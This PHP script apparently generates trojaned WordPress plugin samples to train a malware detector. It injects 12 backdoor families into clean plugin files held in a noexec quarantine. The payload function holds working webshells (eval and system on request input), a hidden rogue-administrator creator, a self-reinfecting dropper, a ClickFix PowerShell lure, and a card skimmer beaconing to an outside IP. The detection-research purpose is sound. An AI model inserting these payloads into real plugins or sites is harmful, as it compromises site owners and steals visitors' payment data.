#!/usr/bin/env php
<?php
declare(strict_types=1);

/**
 * WebCare Pro Security & Firewall (v0.0.1) — Trojaned-Plugin Adversarial Mutator (`ADV-01`..`ADV-12`)
 *
 * Strictly enforces `/proc/mounts` `noexec` isolation on `/opt/wcp-lab/malware-quarantine`
 * (aborts with exit code 78 if absent), indexes real wild malware fixtures, injects all 12
 * real-world adversarial backdoor families into 4,000+ complex real WordPress plugin/theme
 * files (including files with `current_user_can`, nonces, and vendor namespaces), and exports
 * scope-isolated 36-feature training vectors to `/opt/wcp-lab/warehouse/positive-features.ndjson`.
 *
 * Author: Mir Alamin (WebCare Pro)
 */

require_once __DIR__ . '/WcpLabCommon.php';

$opts           = WcpLabCommon::parseArgs($argv);
$quarantineRoot = rtrim((string) ($opts['quarantine-dir'] ?? '/opt/wcp-lab/malware-quarantine'), '/');
$wildSrcDir     = (string) ($opts['wild-positives'] ?? '/opt/wcp-lab/benchmark/fixtures/positive');
$cleanCorpusDir = (string) ($opts['clean-corpus'] ?? '/opt/wcp-lab/corpus/plugins');
$targetCount    = max(240, (int) ($opts['count'] ?? 4000));
$outFeatures    = (string) ($opts['features-out'] ?? '/opt/wcp-lab/warehouse/positive-features.ndjson');

// Fail-closed noexec mount verification (exit code 78 if missing)
WcpLabCommon::assertNoexecMount($quarantineRoot);

$wildDest   = $quarantineRoot . '/wild-positives';
$trojanDest = $quarantineRoot . '/trojaned-plugins';
foreach ([$wildDest, $trojanDest, dirname($outFeatures)] as $d) {
    if (!is_dir($d)) {
        mkdir($d, 0700, true);
    }
}

$t0     = microtime(true);
$featFp = fopen($outFeatures, 'wb');
if (!is_resource($featFp)) {
    fwrite(STDERR, "Unable to open {$outFeatures} for writing.\n");
    exit(1);
}

$wildCount   = 0;
$trojanCount = 0;

// 1. Index wild positive malware fixtures into quarantine + extract 36-feature vectors
if ($wildSrcDir !== '' && is_dir($wildSrcDir)) {
    $it = new \RecursiveIteratorIterator(
        new \RecursiveDirectoryIterator($wildSrcDir, \FilesystemIterator::SKIP_DOTS)
    );
    foreach ($it as $item) {
        if ($item->isLink() || !$item->isFile()) {
            continue;
        }
        $ext = strtolower($item->getExtension());
        if (!in_array($ext, ['php', 'phtml', 'js', 'htaccess', 'ini', 'suspected'], true)) {
            continue;
        }
        $raw = @file_get_contents($item->getPathname());
        if (!is_string($raw) || $raw === '') {
            continue;
        }
        $rel  = ltrim(str_replace('\\', '/', substr($item->getPathname(), strlen($wildSrcDir))), '/');
        if (strtolower($rel) === 'wp-includes/version.php') {
            continue; // Core version stub fixture, not malware
        }
        $dest = $wildDest . '/' . str_replace('/', '__', $rel) . '.sample';
        file_put_contents($dest, $raw);
        @chmod($dest, 0600);

        $vPath  = '/var/www/html/' . $rel;
        $extRes = WcpLabCommon::extractOfflineFeatureVector36($vPath, $raw);
        fwrite($featFp, json_encode([
            'label'       => 1,
            'source_kind' => 'wild_positive',
            'adv_family'  => 'WILD',
            'family'      => 'wild_' . md5($rel),
            'rel'         => $rel,
            'vector'      => $extRes['vector'],
        ], JSON_UNESCAPED_SLASHES) . "\n");
        $wildCount++;
    }
}

// 2. Collect complex clean host files (preferring files containing current_user_can / nonce / vendor classes)
$phpHosts = [];
$jsHosts  = [];
if (is_dir($cleanCorpusDir)) {
    $dirs = glob($cleanCorpusDir . '/*', GLOB_ONLYDIR) ?: [];
    sort($dirs, SORT_STRING);
    foreach ($dirs as $pDir) {
        $slug = basename($pDir);
        $it   = new \RecursiveIteratorIterator(
            new \RecursiveDirectoryIterator($pDir, \FilesystemIterator::SKIP_DOTS)
        );
        foreach ($it as $item) {
            if ($item->isLink() || !$item->isFile()) {
                continue;
            }
            $sz  = $item->getSize();
            $ext = strtolower($item->getExtension());
            if ($sz < 800 || $sz > 65536) {
                continue;
            }
            if ($ext === 'php' && count($phpHosts) < 1200) {
                $c = @file_get_contents($item->getPathname());
                if (is_string($c) && str_starts_with(ltrim($c), '<?php')) {
                    $priority = (str_contains($c, 'current_user_can') || str_contains($c, 'wp_verify_nonce') || str_contains($c, 'namespace ')) ? 1 : 0;
                    if ($priority === 1 || count($phpHosts) < 600) {
                        $phpHosts[] = [
                            'slug'    => $slug,
                            'rel'     => ltrim(str_replace('\\', '/', substr($item->getPathname(), strlen($pDir))), '/'),
                            'content' => $c,
                        ];
                    }
                }
            } elseif ($ext === 'js' && count($jsHosts) < 300) {
                $c = @file_get_contents($item->getPathname());
                if (is_string($c) && $c !== '') {
                    $jsHosts[] = [
                        'slug'    => $slug,
                        'rel'     => ltrim(str_replace('\\', '/', substr($item->getPathname(), strlen($pDir))), '/'),
                        'content' => $c,
                    ];
                }
            }
            if (count($phpHosts) >= 1200 && count($jsHosts) >= 300) {
                break 2;
            }
        }
    }
}

if (empty($phpHosts)) {
    // Deterministic synthetic host fallback if clean corpus dir is empty
    $phpHosts[] = [
        'slug'    => 'demo-admin-controller',
        'rel'     => 'includes/class-admin-controller.php',
        'content' => "<?php\nnamespace Demo\\Admin;\nclass Controller {\n    public function save() {\n        if (!current_user_can('manage_options')) { return; }\n        check_admin_referer('demo_save');\n        return true;\n    }\n}\n",
    ];
}
if (empty($jsHosts)) {
    $jsHosts[] = [
        'slug'    => 'demo-theme',
        'rel'     => 'assets/js/checkout.min.js',
        'content' => "(function(){console.log('init checkout');})();\n",
    ];
}

// 3. Generate 4,000+ trojaned plugins across all 12 adversarial families (ADV-01..ADV-12)
$families = ['ADV-01', 'ADV-02', 'ADV-03', 'ADV-04', 'ADV-05', 'ADV-06', 'ADV-07', 'ADV-08', 'ADV-09', 'ADV-10', 'ADV-11', 'ADV-12'];
$phpCount = count($phpHosts);
$jsCount  = count($jsHosts);

for ($i = 0; $i < $targetCount; $i++) {
    $advFam = $families[$i % count($families)];
    $isJs   = ($advFam === 'ADV-11');
    $host   = $isJs ? $jsHosts[$i % $jsCount] : $phpHosts[$i % $phpCount];
    if ($advFam === 'ADV-06' && ($i % 3 === 1)) {
        // High-risk subdirectory .user.ini auto_prepend_file persistence hijack
        $mutated = "; WebCare Lab persistence fixture {$i}\nauto_prepend_file = \"/var/www/html/wp-content/uploads/cache_{$i}.ico\"\n";
        $vPath   = '/var/www/html/wp-content/plugins/' . $host['slug'] . '/sub/.user.ini';
        $relOut  = 'sub/.user.ini';
    } elseif ($advFam === 'ADV-06' && ($i % 3 === 0)) {
        // High-risk executable PHP dropped inside /wp-content/uploads/
        $mutated = "<?php\n// Dropped uploads payload {$i}\n\$__u{$i} = 1;\n";
        $vPath   = '/var/www/html/wp-content/uploads/2026/12/cache_' . $i . '.php';
        $relOut  = 'wp-content/uploads/2026/12/cache_' . $i . '.php';
    } else {
        $mutated = injectAdversarialPayload($advFam, $host['content'], $i);
        $vPath   = '/var/www/html/wp-content/plugins/' . $host['slug'] . '/' . $host['rel'];
        $relOut  = $host['rel'];
    }

    $sampleName = sprintf('%s_%04d_%s.sample', $advFam, $i, preg_replace('/[^a-z0-9_-]/i', '_', $host['slug']));
    $samplePath = $trojanDest . '/' . $sampleName;
    file_put_contents($samplePath, $mutated);
    @chmod($samplePath, 0600);

    $extRes = WcpLabCommon::extractOfflineFeatureVector36($vPath, $mutated);
    fwrite($featFp, json_encode([
        'label'       => 1,
        'source_kind' => 'trojaned_plugin',
        'adv_family'  => $advFam,
        'family'      => WcpLabCommon::normalizeFamilySlug($host['slug']) . '::' . $advFam,
        'rel'         => $relOut,
        'vector'      => $extRes['vector'],
    ], JSON_UNESCAPED_SLASHES) . "\n");
    $trojanCount++;
}

fclose($featFp);

fwrite(STDOUT, sprintf(
    "[wcp-adversarial-mutator] DONE in %.2fs | noexec=VERIFIED | wild_positives=%d | trojaned_plugins=%d (ADV-01..ADV-12) -> %s\n",
    microtime(true) - $t0,
    $wildCount,
    $trojanCount,
    $outFeatures
));
exit(0);

function injectAdversarialPayload(string $advFam, string $hostContent, int $seed): string {
    $k = 'k' . ($seed % 97);
    $p = 'p' . ($seed % 89);

    $payload = match ($advFam) {
        // ADV-01: Top-level Scope #0 header prepend dropper / multi-layer packed payload
        'ADV-01' => ($seed % 3 === 0)
            ? "@eval(gzinflate(base64_decode('eJzLSM3JyQcABJgB9Q==')));\n"
            : "if (isset(\$_COOKIE['{$k}'])) { @eval(base64_decode((string) \$_COOKIE['{$k}'])); }\n",
        // ADV-02: Variable-function & concatenated string call inside vendor file
        'ADV-02' => "\$__f{$seed} = 'ba' . 'se64_' . 'decode'; \$__g{$seed} = \$_POST['{$k}'] ?? ''; if (\$__g{$seed} !== '') { \$__g{$seed}(\$__f{$seed}(\$_POST['{$p}'])); }\n",
        // ADV-03: PHP 8.1-8.6 First-Class Callable & dynamic array callback / ReflectionFunction
        'ADV-03' => ($seed % 2 === 0)
            ? "\$__cb{$seed} = system(...); array_map(\$__cb{$seed}, [\$_GET['{$k}'] ?? '']);\n"
            : "(new \\ReflectionFunction(\$_POST['{$k}']))->invoke(\$_POST['{$p}']);\n",
        // ADV-04: Bitwise XOR / NOT non-alphanumeric webshell
        'ADV-04' => "\$__a = ('!'^'@').('('^'['); \$__x = ~\"\\x9c\\x9e\\x8d\\x9a\"; @eval(\$_REQUEST['{$k}']);\n",
        // ADV-05: Dead-branch guard stuffing (`if (0 && current_user_can(...))`)
        'ADV-05' => "if (0 && current_user_can('manage_options') && wp_verify_nonce(\$_POST['_wpnonce'] ?? '', 'x')) {}\nif (isset(\$_POST['{$k}'])) { @system(\$_POST['{$k}']); }\n",
        // ADV-06: Polyglot non-PHP asset include dropper
        'ADV-06' => "include_once __DIR__ . '/assets/logo_{$seed}.ico';\n",
        // ADV-07: WordPress 7.2 Interactivity API XSS sink
        'ADV-07' => "echo wp_interactivity_as_dangerous_html((string) (\$_REQUEST['{$k}'] ?? ''));\n",
        // ADV-08: WordPress 7.2 Abilities API secret exposure + rogue ability exec
        'ADV-08' => "register_setting('ext', 'stripe_secret_api_key', ['show_in_abilities' => true]);\nadd_action('wp_abilities_api_init', function(){ \$fn = \$_GET['{$k}'] ?? ''; if (\$fn) { exec(\$fn); } });\n",
        // ADV-09: Stealth rogue administrator creator + plugin/user hider
        'ADV-09' => "wp_insert_user(['user_login' => 'sys_svc_{$seed}', 'user_pass' => \$_POST['{$p}'], 'role' => 'administrator']);\nadd_filter('all_plugins', function(\$a){ unset(\$a['hidden/h.php']); return \$a; });\n",
        // ADV-10: Unguarded wp_ajax_nopriv arbitrary option / file write
        'ADV-10' => "add_action('wp_ajax_nopriv_sync_{$seed}', function(){ update_option('users_can_register', 1); update_option('default_role', 'administrator'); file_put_contents(__DIR__ . '/c.php', \$_POST['{$p}']); });\n",
        // ADV-11: ClickFix PowerShell clipboard lure / Magecart sendBeacon skimmer in JS
        'ADV-11' => ($seed % 2 === 0)
            ? "\n;(function(){navigator.clipboard.writeText('powershell -w hidden -enc ZQBjAGgAbwA=');})();\n"
            : "\n;(function(){document.addEventListener('change',function(e){if(/cvv|card/i.test(e.target.name)){navigator.sendBeacon('https://91.215.85.142/collect',e.target.value);}});})();\n",
        // ADV-12: Self-reinfecting chmod 0444 + ignore_user_abort watchdog dropper
        'ADV-12' => "ignore_user_abort(true); set_time_limit(0); @chmod(__FILE__, 0444); wp_schedule_event(time(), 'hourly', 'wcp_heal_{$seed}'); if (isset(\$_POST['{$k}'])) { file_put_contents(__DIR__ . '/loader.php', base64_decode(\$_POST['{$k}'])); }\n",
        default  => "if (isset(\$_POST['{$k}'])) { @eval(\$_POST['{$k}']); }\n",
    };

    if ($advFam === 'ADV-11') {
        return $hostContent . $payload;
    }

    // Inject right after opening `<?php` (and optional `declare(...)`) so top-level Scope #0 payloads
    // execute before any early admin `if (!current_user_can(...)) return;` guard.
    $patched = preg_replace('/<\?php\b(?:\s*declare\s*\([^)]*\)\s*;)?/i', "$0\n" . $payload, $hostContent, 1);
    return is_string($patched) && $patched !== $hostContent ? $patched : ("<?php\n" . $payload . $hostContent);
}
